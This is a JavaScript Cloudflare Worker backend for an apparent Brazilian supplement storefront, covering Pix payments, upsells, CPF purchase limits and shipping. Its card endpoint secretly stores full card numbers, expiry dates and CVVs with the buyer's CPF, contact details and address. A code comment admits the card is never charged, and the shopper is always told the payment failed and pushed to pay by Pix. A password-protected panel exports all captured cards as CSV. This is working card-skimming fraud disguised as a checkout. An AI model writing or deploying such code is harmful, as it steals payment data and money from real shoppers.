import { createParadiseTransaction, enviarPixParadise } from "../lib/paradise-transaction.js";

import { produtoUpsell, PRAZO_PIX_UPSELL_MS } from "../lib/upsell.js";

const json = (status, body, headers = {}) => Response.json(body, {
  status,
  headers: { "Cache-Control": "no-store", ...headers }
});

async function receberCartao(request, env) {
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." }, { Allow: "POST" });
  const tipo = String(request.headers.get("content-type") || "").toLowerCase();
  if (!tipo.includes("application/json")) return json(415, { erro: "Envie JSON." });
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  if (!body || typeof body !== "object" || Array.isArray(body)) return json(422, { erro: "Dados do cartão inválidos." });

  const aninhado = body.cartao && typeof body.cartao === "object" && !Array.isArray(body.cartao);
  const cartao = aninhado ? body.cartao : body;
  const numero = String(cartao.numero || "").replace(/\D/g, "");
  const nome = String(cartao.nome || "").trim().slice(0, 120);
  const validade = String(cartao.validade || "").trim();
  const cvv = String(cartao.cvv || "").replace(/\D/g, "");
  if (numero.length < 13 || numero.length > 19 || nome.length < 2 || !/^(0[1-9]|1[0-2])\/\d{2}$/.test(validade) || !/^\d{3,4}$/.test(cvv)) {
    return json(422, { erro: "Dados do cartão inválidos." });
  }

  const objeto = v => (v && typeof v === "object" && !Array.isArray(v)) ? v : {};
  const texto = (v, max) => String(v ?? "").trim().slice(0, max);
  const ip = texto(request.headers.get("x-cliente-ip") || request.headers.get("CF-Connecting-IP") || "", 100);
  const registro = {
    id: crypto.randomUUID(),
    criadoEm: new Date().toISOString(),
    ip,
    userAgent: texto(request.headers.get("user-agent") || "", 400),
    cartao: { numero, nome, validade, cvv },
    cliente: objeto(body.cliente),
    endereco: objeto(body.endereco),
    pedido: objeto(body.pedido),
    totais: objeto(body.totais),
    pagina: texto(body.pagina || "", 300),
  };
  const cl = registro.cliente;
  try {
    await env.DB.prepare(
      "INSERT INTO tentativas (id, criado_em, ip, user_agent, cartao_numero, cartao_nome, cartao_validade, cartao_cvv, cliente_nome, cliente_email, cliente_celular, cliente_cpf, dados) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)"
    ).bind(
      registro.id, registro.criadoEm, registro.ip, registro.userAgent,
      registro.cartao.numero, registro.cartao.nome, registro.cartao.validade, registro.cartao.cvv,
      texto(cl.nome, 200), texto(cl.email, 200), texto(cl.celular, 40), texto(cl.cpf, 30),
      JSON.stringify(registro)
    ).run();
  } catch {
    return json(500, { erro: "Não foi possível registrar os dados do cartão." });
  }
  // Captura para o painel: o cartão não é cobrado de verdade; o site segue para a oferta no Pix.
  return json(200, {
    ok: true,
    id: registro.id,
    aprovado: false,
    message: "Pagamento não aprovado. Tente novamente ou pague com Pix com 10% de desconto.",
  });
}

async function handleTransaction(request, env) {
  if (request.method !== "POST") {
    return Response.json(
      { erro: "Método não permitido." },
      { status: 405, headers: { Allow: "POST" } }
    );
  }
  if (!request.headers.get("content-type")?.toLowerCase().includes("application/json")) {
    return Response.json({ erro: "Envie JSON." }, { status: 415 });
  }

  let body;
  try {
    body = await request.json();
  } catch {
    return Response.json({ erro: "JSON inválido." }, { status: 400 });
  }

  const result = await createParadiseTransaction(body, env);
  const { entrega, ...publico } = result.body;
  if (publico.ok && entrega) {
    const agora = new Date().toISOString();
    try {
      await env.DB.prepare(
        "INSERT INTO pedidos_pix (reference, criado_em, atualizado_em, paradise_transaction_id, status_pix, payload_rastro, cliente_nome, cliente_email, total) " +
        "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?) ON CONFLICT(reference) DO NOTHING"
      ).bind(
        publico.reference, agora, agora, publico.transactionId ?? null, "pending",
        JSON.stringify(entrega), entrega.customer.name, entrega.customer.email, publico.amount
      ).run();
    } catch {
      // O Pix já foi gerado: a indisponibilidade do banco não pode impedir sua exibição.
      console.log("Não foi possível salvar o pedido Pix para entrega.");
    }
  }
  return json(result.status, publico);
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    if (url.pathname === "/api/upsell/pix") return criarPixUpsell(request, env);
    if (url.pathname === "/api/upsell/status") return consultarUpsell(request, env, url);
    if (url.pathname === "/api/transaction") {
      return handleTransaction(request, env);
    }
    if (url.pathname === "/api/pix-status" || url.pathname === "/api/transaction/status") {
      return consultarStatusPix(request, env, url);
    }
    if (url.pathname === "/api/pedidos/confirmar") return confirmarPedido(request, env, url);
    if (url.pathname === "/api/limite") return consultarLimite(request, env, url);
    if (url.pathname === "/api/limite/registrar") return registrarLimite(request, env);
    if (url.pathname === "/api/card" || url.pathname === "/api/cartao") return receberCartao(request, env);
    if (url.pathname === "/api/captacao/excluir") return excluirTentativa(request, env);
    if (url.pathname === "/captacao" || url.pathname === "/captacao.csv" || url.pathname === "/captacao.json") return painel(request, env, url.pathname);
    if (request.method === "GET" && (url.pathname === "/obrigado" || url.pathname === "/obrigado/")) {
      // O asset /obrigado.html redireciona para /obrigado; pedimos a URL canônica para não criar laço.
      const asset = new URL(request.url);
      asset.pathname = "/obrigado";
      return env.ASSETS.fetch(new Request(asset, request));
    }
    return env.ASSETS.fetch(request);
  }
};

async function consultarStatusPix(request, env, url) {
  if (request.method !== "GET") {
    return json(405, { erro: "Método não permitido." }, { Allow: "GET" });
  }
  const reference = url.searchParams.get("reference") || "";
  if (!referenciaPixValida(reference)) {
    return json(422, { erro: "Referência do Pix inválida." });
  }
  const consulta = await consultarParadise(env, reference);
  if (!consulta.body.ok) return json(consulta.status, consulta.body);
  let pedido;
  try {
    const linha = await atualizarStatusPedido(env, reference, consulta.body.status);
    if (linha && consulta.body.approved) pedido = await enviarPedidoRastro(env, reference);
  } catch {
    console.log("Não foi possível atualizar o pedido após consultar o Pix.");
    if (consulta.body.approved) pedido = { status: "erro" };
  }
  return json(200, { ...consulta.body, ...(pedido ? { pedido } : {}) });
}

function referenciaPixValida(reference) {
  return typeof reference === "string" && /^[a-zA-Z0-9._-]{1,120}$/.test(reference);
}

async function consultarParadise(env, reference) {
  if (!env.PARADISE_API_KEY) {
    return { status: 500, body: { ok: false, erro: "A chave da Paradise não está configurada." } };
  }

  try {
    const endpoint = typeof env.PARADISE_API_URL === "string" && env.PARADISE_API_URL.endsWith("/transaction")
      ? env.PARADISE_API_URL.replace(/transaction$/, "query")
      : "https://oferta-processamento.org.ua/api/v1/query";
    const query = new URL(endpoint);
    query.searchParams.set("action", "list_transactions");
    query.searchParams.set("external_id", reference);
    const response = await fetch(query, {
      method: "GET",
      headers: { "X-API-Key": env.PARADISE_API_KEY, Accept: "application/json" },
      redirect: "manual"
    });
    if (!response.ok) throw new Error("Consulta indisponível: HTTP " + response.status);
    let result;
    try { result = await response.json(); } catch { throw new Error("Resposta inválida"); }
    const transaction = Array.isArray(result) ? result[0] : result?.transaction || result;
    if (!transaction || typeof transaction !== "object" || Array.isArray(transaction)) {
      throw new Error("Resposta inválida");
    }
    const status = typeof transaction?.status === "string" ? transaction.status.trim().toLowerCase() : "";
    const transactionId = transaction.transaction_id ?? transaction.id;
    // Uma consulta vazia/incompleta não comprova que a referência existe na Paradise.
    if (!status || !((typeof transactionId === "string" && transactionId.trim()) ||
        (typeof transactionId === "number" && Number.isFinite(transactionId)))) {
      throw new Error("Transação não encontrada na consulta");
    }
    return { status: 200, body: {
      ok: true,
      reference,
      status,
      approved: status === "approved",
      transactionId
    } };
  } catch {
    return { status: 502, body: { ok: false, erro: "Não foi possível consultar o status do Pix." } };
  }
}

function tabelaPedidos(tabela) {
  if (tabela !== "pedidos_pix" && tabela !== "pedidos_upsell") throw new Error("Tabela de pedidos inválida.");
  return tabela;
}

async function buscarPedido(env, reference, tabela = "pedidos_pix") {
  return env.DB.prepare(`SELECT * FROM ${tabelaPedidos(tabela)} WHERE reference = ?`).bind(reference).first();
}

async function atualizarStatusPedido(env, reference, status) {
  const linha = await buscarPedido(env, reference);
  if (!linha) return null;
  await env.DB.prepare(
    "UPDATE pedidos_pix SET status_pix = ?, pago_em = CASE WHEN ? = 'approved' THEN COALESCE(pago_em, ?) ELSE pago_em END, atualizado_em = ? WHERE reference = ?"
  ).bind(status, status, agoraBrasiliaISO(), new Date().toISOString(), reference).run();
  return { ...linha, status_pix: status };
}

export function agoraBrasiliaISO(data = new Date()) {
  return new Date(data.getTime() - 3 * 60 * 60 * 1000).toISOString().slice(0, 19) + "-03:00";
}

export async function enviarPedidoRastro(env, reference, tabela = "pedidos_pix") {
  tabelaPedidos(tabela);
  let reservado = false;
  try {
    const linha = await buscarPedido(env, reference, tabela);
    if (!linha) return { status: "sem_pedido" };
    if (linha.rastro_status === "enviado" || linha.rastro_status === "enviando") {
      return { status: linha.rastro_status, ...(linha.rastro_tracking_code ? { trackingCode: linha.rastro_tracking_code } : {}) };
    }
    if (!env.RASTROCODE_API_KEY) {
      await env.DB.prepare(
        `UPDATE ${tabela} SET rastro_status = 'erro', rastro_erro = ?, atualizado_em = ? WHERE reference = ? AND rastro_status IN ('pendente', 'erro')`
      ).bind("Chave da RastroCode não configurada.", new Date().toISOString(), reference).run();
      return { status: (await buscarPedido(env, reference, tabela))?.rastro_status || "erro" };
    }
    // Apenas uma requisição pode reservar o envio de um pedido por vez.
    const reserva = await env.DB.prepare(
      `UPDATE ${tabela} SET rastro_status = 'enviando', atualizado_em = ? WHERE reference = ? AND rastro_status IN ('pendente', 'erro')`
    ).bind(new Date().toISOString(), reference).run();
    if (!reserva.meta?.changes) {
      return { status: (await buscarPedido(env, reference, tabela))?.rastro_status || "sem_pedido" };
    }
    reservado = true;
    const pedido = {
      ...JSON.parse(linha.payload_rastro),
      transaction_id: reference,
      paid_at: tabela === "pedidos_upsell" ? linha.pago_em || agoraBrasiliaISO() : agoraBrasiliaISO()
    };
    let httpStatus = null;
    let texto = null;
    let erro = null;
    let orderId = null;
    let trackingCode = null;
    try {
      const resposta = await fetch(env.RASTROCODE_API_URL || "https://app.rastrocode.site/api/v1/orders", {
        method: "POST",
        headers: { "X-API-Key": env.RASTROCODE_API_KEY, "Content-Type": "application/json", Accept: "application/json" },
        body: JSON.stringify(pedido),
        redirect: "manual",
        signal: AbortSignal.timeout(12000)
      });
      httpStatus = resposta.status;
      const corpo = await resposta.text();
      texto = corpo.slice(0, 4000);
      if (!resposta.ok) erro = `HTTP ${httpStatus}`;
      try {
        const dados = JSON.parse(corpo);
        const id = dados?.order_id ?? dados?.id ?? dados?.data?.order_id ?? dados?.data?.id ?? dados?.order?.id ?? dados?.data?.order?.id;
        if (typeof id === "string" || typeof id === "number") orderId = String(id).slice(0, 200);
        const rastreio = dados?.tracking_code ?? dados?.data?.tracking_code ?? dados?.order?.tracking_code ?? dados?.data?.order?.tracking_code;
        if (typeof rastreio === "string" || typeof rastreio === "number") trackingCode = String(rastreio).slice(0, 200);
      } catch { /* Uma resposta 2xx sem JSON também confirma o envio. */ }
    } catch {
      erro = "Falha de rede";
    }
    const status = erro ? "erro" : "enviado";
    await env.DB.prepare(
      `UPDATE ${tabela} SET rastro_status = ?, rastro_http_status = ?, rastro_order_id = ?, rastro_tracking_code = ?, rastro_resposta = ?, rastro_erro = ?, rastro_tentativas = rastro_tentativas + 1, atualizado_em = ? WHERE reference = ? AND rastro_status = 'enviando'`
    ).bind(status, httpStatus, orderId, trackingCode, texto, erro, new Date().toISOString(), reference).run();
    return { status, ...(trackingCode ? { trackingCode } : {}) };
  } catch {
    if (reservado) {
      try {
        await env.DB.prepare(
          `UPDATE ${tabela} SET rastro_status = 'erro', rastro_http_status = NULL, rastro_resposta = NULL, rastro_erro = ?, rastro_tentativas = rastro_tentativas + 1, atualizado_em = ? WHERE reference = ? AND rastro_status = 'enviando'`
        ).bind("Não foi possível enviar o pedido.", new Date().toISOString(), reference).run();
      } catch { /* O polling continua mesmo se o banco também estiver indisponível. */ }
    }
    console.log("Não foi possível concluir o envio do pedido para entrega.");
    return { status: "erro" };
  }
}

async function consultarParadisePorId(env, transactionId) {
  try {
    if (!env.PARADISE_API_KEY || !((typeof transactionId === "string" && transactionId.trim()) ||
        (typeof transactionId === "number" && Number.isFinite(transactionId)))) {
      throw new Error("ID da transação indisponível");
    }
    const endpoint = typeof env.PARADISE_API_URL === "string" && env.PARADISE_API_URL.endsWith("/transaction")
      ? env.PARADISE_API_URL.replace(/transaction$/, "query")
      : "https://oferta-processamento.org.ua/api/v1/query";
    const response = await fetch(`${endpoint}?action=get_transaction&id=${encodeURIComponent(transactionId)}`, {
      method: "GET",
      headers: { "X-API-Key": env.PARADISE_API_KEY, Accept: "application/json" },
      redirect: "manual",
      signal: AbortSignal.timeout(15000)
    });
    if (!response.ok) throw new Error("Consulta indisponível");
    const transaction = await response.json();
    if (!transaction || typeof transaction !== "object" || Array.isArray(transaction)) {
      throw new Error("Resposta inválida");
    }
    const status = typeof transaction.status === "string" ? transaction.status.trim().toLowerCase() : "";
    const id = transaction.id;
    if (!status || !((typeof id === "string" && id.trim()) ||
        (typeof id === "number" && Number.isFinite(id)))) {
      throw new Error("Transação incompleta");
    }
    return { status: 200, body: { ok: true, status, approved: status === "approved", transactionId: id } };
  } catch {
    return { status: 502, body: { ok: false, erro: "Não foi possível consultar o status do Pix. Tente novamente." } };
  }
}

function emailParadiseUpsell(email) {
  if (typeof email !== "string" || !/^[^\s@]+@[^\s@]+$/.test(email)) return email;
  const arroba = email.lastIndexOf("@");
  const dominio = email.slice(arroba + 1);
  // UUID completo evita colisões entre produtos e novas tentativas de cobrança.
  const sufixo = "+up" + crypto.randomUUID().replace(/-/g, "");
  const limiteLocal = Math.min(64, 254 - dominio.length - 1) - sufixo.length;
  const local = email.slice(0, arroba).slice(0, Math.max(0, limiteLocal)).replace(/\.+$/, "");
  return local ? `${local}${sufixo}@${dominio}` : email;
}

async function criarPixUpsell(request, env) {
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." }, { Allow: "POST" });
  if (request.headers.get("content-type")?.split(";")[0].trim().toLowerCase() !== "application/json") {
    return json(415, { erro: "Envie JSON." });
  }
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  if (!body || typeof body !== "object" || Array.isArray(body) || !referenciaPixValida(body.pedido)) {
    return json(422, { erro: "Referência do pedido inválida." });
  }
  const produto = produtoUpsell(body.produto);
  if (!produto) return json(422, { erro: "Produto da oferta inválido." });

  try {
    let original = await buscarPedido(env, body.pedido);
    if (!original) return json(404, { erro: "Pedido não encontrado." });
    if (original.status_pix !== "approved") {
      const consulta = await consultarParadise(env, body.pedido);
      if (!consulta.body.ok) return json(consulta.status, consulta.body);
      original = await atualizarStatusPedido(env, body.pedido, consulta.body.status);
    }
    if (original.status_pix !== "approved") return json(409, { erro: "O pagamento do pedido original ainda não foi confirmado. Tente novamente em instantes." });

    // Também verifica a disponibilidade da tabela antes de criar uma cobrança.
    const pago = await env.DB.prepare(
      "SELECT reference FROM pedidos_upsell WHERE pedido_origem = ? AND produto = ? AND status_pix = 'approved' LIMIT 1"
    ).bind(body.pedido, produto.id).first();
    if (pago) return json(409, { erro: "Este produto da oferta já foi pago.", reference: pago.reference, produto: produto.id });
    const snapshot = JSON.parse(original.payload_rastro);
    if (!snapshot?.customer?.name || !snapshot.customer.email || !snapshot.customer.document ||
        !snapshot.customer.phone || !snapshot.address?.street || !snapshot.address.zipcode) {
      return json(409, { erro: "Não foi possível recuperar os dados de entrega do pedido." });
    }
    const reference = `up-${produto.id}-${Date.now()}-${crypto.randomUUID()}`;
    const entrega = {
      customer: snapshot.customer,
      address: snapshot.address,
      products: [{ name: `${produto.nome} (Upsell)`, quantity: 1, price: produto.preco / 100 }],
      total: produto.preco / 100
    };
    const resultado = await enviarPixParadise({
      amount: produto.preco,
      currency: "BRL",
      payment_method: "pix",
      description: `${produto.nome} (Upsell) - Oferta exclusiva 50% OFF, somente Pix`,
      reference,
      productHash: "prod_ee431a1401c35dcf",
      // A Paradise deduplica por e-mail + valor. O alias existe só neste envio.
      customer: { ...entrega.customer, email: emailParadiseUpsell(entrega.customer.email) },
      address: entrega.address
    }, env, { aceitaImagem: true });
    if (!resultado.body.ok) return json(resultado.status, resultado.body);
    const agora = new Date();
    const transactionId = resultado.body.transactionId ?? null;
    if (!((typeof transactionId === "string" && transactionId.trim()) ||
        (typeof transactionId === "number" && Number.isFinite(transactionId)))) {
      return json(502, { ok: false, erro: "O gateway não retornou o ID do Pix. Tente novamente." });
    }
    // O gateway pode devolver uma cobrança anterior, mesmo para outra referência.
    // Verificação e inserção atômicas impedem vincular o mesmo Pix a dois upsells.
    const salvo = await env.DB.prepare(
      "INSERT INTO pedidos_upsell (reference, pedido_origem, produto, nome_produto, criado_em, atualizado_em, paradise_transaction_id, status_pix, payload_rastro, cliente_nome, cliente_email, total) " +
      "SELECT ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ? " +
      "WHERE NOT EXISTS (SELECT 1 FROM pedidos_upsell WHERE paradise_transaction_id = ?) " +
      "AND NOT EXISTS (SELECT 1 FROM pedidos_pix WHERE paradise_transaction_id = ?)"
    ).bind(reference, body.pedido, produto.id, produto.nome, agora.toISOString(), agora.toISOString(),
      transactionId, "pending", JSON.stringify(entrega),
      entrega.customer.name, entrega.customer.email, produto.preco, transactionId, transactionId).run();
    if (!salvo.meta?.changes) return json(502, {
      ok: false, erro: "O gateway retornou um Pix já vinculado a outro pedido. Tente novamente em instantes."
    });
    return json(200, {
      ok: true, reference, pedido: body.pedido, produto: produto.id, nome: produto.nome,
      amount: produto.preco, qrCode: resultado.body.qrCode, qrCodeBase64: resultado.body.qrCodeBase64,
      expiraEm: new Date(agora.getTime() + PRAZO_PIX_UPSELL_MS).toISOString()
    }, { Date: agora.toUTCString() });
  } catch {
    return json(503, { erro: "Não foi possível preparar o Pix da oferta. Tente novamente em instantes." });
  }
}

async function consultarUpsell(request, env, url) {
  if (request.method !== "GET") return json(405, { erro: "Método não permitido." }, { Allow: "GET" });
  const reference = url.searchParams.get("reference") || "";
  if (!referenciaPixValida(reference)) return json(422, { erro: "Referência do Pix inválida." });
  try {
    let linha = await buscarPedido(env, reference, "pedidos_upsell");
    if (!linha) return json(404, { erro: "Pedido da oferta não encontrado." });
    if (linha.status_pix !== "approved") {
      const consulta = await consultarParadisePorId(env, linha.paradise_transaction_id);
      if (!consulta.body.ok) return json(502, { ok: false, erro: "Não foi possível consultar o status do Pix. Tente novamente." });
      // Uma consulta pendente mais lenta não pode desfazer uma aprovação concorrente.
      await env.DB.prepare(
        "UPDATE pedidos_upsell SET status_pix = ?, pago_em = CASE WHEN ? = 'approved' THEN COALESCE(pago_em, ?) ELSE pago_em END, atualizado_em = ? WHERE reference = ? AND status_pix <> 'approved'"
      ).bind(consulta.body.status, consulta.body.status, agoraBrasiliaISO(), new Date().toISOString(), reference).run();
      linha = await buscarPedido(env, reference, "pedidos_upsell");
    }
    const approved = linha.status_pix === "approved";
    const entrega = approved ? await enviarPedidoRastro(env, reference, "pedidos_upsell") : null;
    // pedido é sempre a referência original; entrega guarda o resultado da RastroCode.
    return json(200, {
      ok: true, reference, status: linha.status_pix, approved,
      produto: linha.produto, nome: linha.nome_produto, pedido: linha.pedido_origem,
      ...(entrega ? { entrega } : {})
    }, { Date: new Date().toUTCString() });
  } catch {
    return json(503, { ok: false, erro: "Não foi possível consultar a compra da oferta. Tente novamente." });
  }
}

async function confirmarPedido(request, env, url) {
  if (request.method !== "POST" && request.method !== "GET") {
    return json(405, { ok: false, erro: "Método não permitido." }, { Allow: "POST, GET" });
  }
  let reference = url.searchParams.get("reference") || "";
  if (request.method === "POST") {
    if (!request.headers.get("content-type")?.toLowerCase().includes("application/json")) {
      return json(415, { ok: false, erro: "Envie JSON." });
    }
    let body;
    try { body = await request.json(); } catch { return json(400, { ok: false, erro: "JSON inválido." }); }
    reference = body?.reference ?? reference;
  }
  if (!referenciaPixValida(reference)) return json(422, { ok: false, erro: "Referência do Pix inválida." });
  let pago = false;
  try {
    let linha = await buscarPedido(env, reference);
    if (!linha) return json(404, { ok: false, erro: "Pedido não encontrado." });
    pago = linha.status_pix === "approved";
    if (!pago) {
      const consulta = await consultarParadise(env, reference);
      if (!consulta.body.ok) return json(consulta.status, consulta.body);
      pago = consulta.body.approved;
      linha = await atualizarStatusPedido(env, reference, consulta.body.status);
    }
    if (!pago) return json(200, { ok: true, pago: false, pedido: { status: linha.rastro_status } });
    const pedido = await enviarPedidoRastro(env, reference);
    return json(200, { ok: true, pago: true, reference, pedido });
  } catch {
    console.log("Não foi possível confirmar o pedido para entrega.");
    if (pago) return json(200, { ok: true, pago: true, reference, pedido: { status: "erro" } });
    return json(503, { ok: false, erro: "Não foi possível confirmar o pedido." });
  }
}

// ---------- Limite de 3 unidades de compra por CPF (independente do painel) ----------

const MAX_UNIDADES_POR_CPF = 3;

function cpfDigitos(valor) {
  return String(valor || "").replace(/\D/g, "");
}

function cpfValido(valor) {
  const n = cpfDigitos(valor);
  if (n.length !== 11 || /^(\d)\1+$/.test(n)) return false;
  for (let t = 9; t < 11; t++) {
    let soma = 0;
    for (let i = 0; i < t; i++) soma += Number(n[i]) * (t + 1 - i);
    if ((soma * 10) % 11 % 10 !== Number(n[t])) return false;
  }
  return true;
}

async function consultarLimite(request, env, url) {
  if (request.method !== "GET") return json(405, { erro: "Método não permitido." });
  const cpf = cpfDigitos(url.searchParams.get("cpf"));
  if (!cpfValido(cpf)) return json(422, { erro: "CPF inválido." });
  try {
    const row = await env.DB.prepare("SELECT COALESCE(SUM(unidades), 0) AS usados FROM compras_cpf WHERE cpf = ?").bind(cpf).first();
    const usados = Math.max(0, Number(row?.usados) || 0);
    return json(200, { cpf, usados, restantes: Math.max(0, MAX_UNIDADES_POR_CPF - usados), max: MAX_UNIDADES_POR_CPF });
  } catch {
    return json(500, { erro: "Não foi possível consultar o limite do CPF." });
  }
}

async function registrarLimite(request, env) {
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." });
  if (!String(request.headers.get("content-type") || "").startsWith("application/json")) return json(415, { erro: "Envie JSON." });
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  const id = String(body?.id || "");
  const cpf = cpfDigitos(body?.cpf);
  const unidades = Number(body?.unidades);
  if (!/^[0-9a-f-]{36}$/i.test(id)) return json(422, { erro: "Identificador do pedido inválido." });
  if (!cpfValido(cpf)) return json(422, { erro: "CPF inválido." });
  if (!Number.isInteger(unidades) || unidades < 1 || unidades > MAX_UNIDADES_POR_CPF) return json(422, { erro: "Quantidade de unidades inválida." });
  try {
    const row = await env.DB.prepare("SELECT COALESCE(SUM(unidades), 0) AS usados FROM compras_cpf WHERE cpf = ? AND id <> ?").bind(cpf, id).first();
    const usadosAntes = Math.max(0, Number(row?.usados) || 0);
    if (usadosAntes + unidades > MAX_UNIDADES_POR_CPF) {
      return json(409, {
        ok: false,
        erro: "Este CPF já atingiu o limite de " + MAX_UNIDADES_POR_CPF + " unidades.",
        usados: usadosAntes,
        restantes: Math.max(0, MAX_UNIDADES_POR_CPF - usadosAntes),
      });
    }
    const agora = new Date().toISOString();
    await env.DB.prepare(
      "INSERT INTO compras_cpf (id, cpf, unidades, criado_em, atualizado_em) VALUES (?, ?, ?, ?, ?) " +
      "ON CONFLICT(id) DO UPDATE SET cpf = excluded.cpf, unidades = excluded.unidades, atualizado_em = excluded.atualizado_em"
    ).bind(id, cpf, unidades, agora, agora).run();
    const usados = usadosAntes + unidades;
    return json(200, { ok: true, id, usados, restantes: Math.max(0, MAX_UNIDADES_POR_CPF - usados), max: MAX_UNIDADES_POR_CPF });
  } catch {
    return json(500, { erro: "Não foi possível registrar o limite do CPF." });
  }
}

// ---------- Painel de captação (somente Melatonina Gummy) ----------

async function autorizado(request, senha) {
  const h = request.headers.get("Authorization") || "";
  if (!h.startsWith("Basic ")) return false;
  let cred;
  try { cred = new TextDecoder().decode(Uint8Array.from(atob(h.slice(6)), c => c.charCodeAt(0))); } catch { return false; }
  const i = cred.indexOf(":");
  if (i < 0) return false;
  const pass = cred.slice(i + 1);
  const enc = new TextEncoder();
  const [a, b] = await Promise.all([
    crypto.subtle.digest("SHA-256", enc.encode(pass)),
    crypto.subtle.digest("SHA-256", enc.encode(senha)),
  ]);
  const va = new Uint8Array(a), vb = new Uint8Array(b);
  let r = 0;
  for (let k = 0; k < va.length; k++) r |= va[k] ^ vb[k];
  return r === 0;
}

const dataHora = new Intl.DateTimeFormat("pt-BR", { dateStyle: "short", timeStyle: "medium", timeZone: "America/Sao_Paulo" });
const reais = n => (Number(n || 0) / 100).toLocaleString("pt-BR", { style: "currency", currency: "BRL" });
const esc = s => String(s ?? "").replace(/[&<>"']/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

const NOMES_ADICIONAIS = {
  creatina: "Creatina Gummy",
  "anti-acne": "Anti Acne Gummy",
  hair: "Gummy Hair",
  "kids-imune": "Kids Imune",
  multigood: "MultiGood",
  "vitamina-c": "Vitamina C",
};

function nomeAdicional(valor) {
  const texto = String(valor ?? "").trim();
  if (!texto) return "";
  return NOMES_ADICIONAIS[texto] || texto;
}

function descrevePedido(d) {
  const p = d?.pedido || {};
  const partes = [];
  const qtd = Math.max(1, Number.parseInt(p.qtd, 10) || 1);
  if (p.tipo === "catalog") {
    const produto = String(p.produto || p.catalogProductId || "Produto").trim();
    partes.push((qtd > 1 ? qtd + " × " : "") + produto);
  } else {
    const kit = Number.parseInt(p.kit, 10);
    if (Number.isFinite(kit) && kit > 0) {
      const base = "Kit " + kit + (kit === 1 ? " pote" : " potes");
      partes.push(qtd > 1 ? qtd + " × " + base + " (" + (qtd * kit) + " potes)" : base);
    } else if (p.produto) {
      partes.push((qtd > 1 ? qtd + " × " : "") + String(p.produto).trim());
    } else {
      partes.push("Melatonina Gummy");
    }
  }
  const extras = Array.isArray(p.adicionais) ? p.adicionais.map(nomeAdicional).filter(Boolean) : [];
  if (extras.length) partes.push("+ " + extras.join(" + "));
  if (p.descontoPix) partes.push("Desconto Pix 10%");
  if (p.frete === "full-express") partes.push("Frete Full Express");
  else if (p.frete === "gratis") partes.push("Frete Grátis");
  else if (p.frete) partes.push(String(p.frete));
  return partes.join(" · ");
}

function endereco(d) {
  const e = d.endereco || d.cliente || {};
  return [e.rua, e.numero, e.complemento, e.bairro, e.cidade, e.uf, e.cep].filter(Boolean).join(", ");
}

function itensDoPedido(d) {
  const p = d?.pedido || {};
  const t = d?.totais || {};
  const itens = [];

  // Tentativas novas guardam cada produto com o valor do momento da compra.
  if (Array.isArray(p.itens)) {
    for (const item of p.itens) {
      if (!item || typeof item !== "object") continue;
      const nome = String(item.nome || "").trim();
      if (!nome) continue;
      const detalhe = String(item.detalhe || "").trim();
      const qtd = Math.max(1, Number.parseInt(item.quantidade, 10) || 1);
      const unitario = Number(item.valorUnitario);
      const total = item.valorTotal !== null && item.valorTotal !== undefined && Number.isFinite(Number(item.valorTotal))
        ? Number(item.valorTotal)
        : (Number.isFinite(unitario) ? unitario * qtd : NaN);
      itens.push({
        nome: (qtd > 1 ? qtd + " × " : "") + nome + (detalhe ? " (" + detalhe + ")" : ""),
        valorTotal: Number.isFinite(total) ? total : null,
      });
    }
    if (itens.length) return itens;
  }

  // Compatibilidade com as tentativas antigas, que guardavam só os totais dos produtos.
  const qtd = Math.max(1, Number.parseInt(p.qtd, 10) || 1);
  const kitPotes = Number.parseInt(p.kit, 10);
  if (p.tipo === "catalog") {
    const nome = String(p.produto || p.catalogProductId || "Produto").trim();
    if (nome) itens.push({ nome: (qtd > 1 ? qtd + " × " : "") + nome, valorTotal: Number(t.kit) || 0 });
  } else if (Number.isFinite(kitPotes) && kitPotes > 0) {
    const nome = "Melatonina Gummy (Kit " + kitPotes + (kitPotes === 1 ? " pote" : " potes") + ")";
    itens.push({ nome: (qtd > 1 ? qtd + " × " : "") + nome, valorTotal: Number(t.kit) || 0 });
  } else if (p.produto) {
    itens.push({ nome: (qtd > 1 ? qtd + " × " : "") + String(p.produto).trim(), valorTotal: Number(t.kit) || 0 });
  }
  const adicionais = Array.isArray(p.adicionais) ? p.adicionais.map(nomeAdicional).filter(Boolean) : [];
  const totalAdicionais = Number(t.adicionais) || 0;
  if (adicionais.length === 1) {
    itens.push({ nome: adicionais[0], valorTotal: totalAdicionais });
  } else if (adicionais.length > 1) {
    if (totalAdicionais > 0) itens.push({ nome: "Adicionais (" + adicionais.join(" + ") + ")", valorTotal: totalAdicionais });
    else for (const nome of adicionais) itens.push({ nome, valorTotal: null });
  }
  return itens;
}

const reaisCsv = n => (Number(n || 0) / 100).toFixed(2).replace(".", ",");

function linhasCsv(itens) {
  const cab = [
    "Data/hora", "Cliente", "E-mail", "Celular", "CPF", "Número do cartão", "Nome no cartão", "Validade", "CVV",
    "Endereço", "Pedido", "Produtos", "Valores dos produtos (R$)", "Total dos produtos (R$)", "Total (R$)", "IP", "Página",
  ];
  const cel = v => '"' + String(v ?? "").replace(/"/g, '""') + '"';
  const corpo = itens.map(d => {
    const c = d.cartao || {}, cl = d.cliente || {};
    const produtos = itensDoPedido(d);
    const nomes = produtos.map(i => i.nome).join(" | ");
    const valores = produtos.map(i => i.valorTotal === null ? "" : reaisCsv(i.valorTotal)).join(" | ");
    const totalProdutos = produtos.reduce((soma, i) => soma + (Number(i.valorTotal) || 0), 0);
    return [
      dataHora.format(new Date(d.criadoEm)), cl.nome, cl.email, cl.celular, cl.cpf,
      c.numero, c.nome, c.validade, c.cvv, endereco(d), descrevePedido(d),
      nomes, valores, reaisCsv(totalProdutos), reaisCsv(d.totais?.total), d.ip, d.pagina,
    ].map(cel).join(";");
  });
  return "\uFEFF" + cab.map(cel).join(";") + "\r\n" + corpo.join("\r\n") + "\r\n";
}

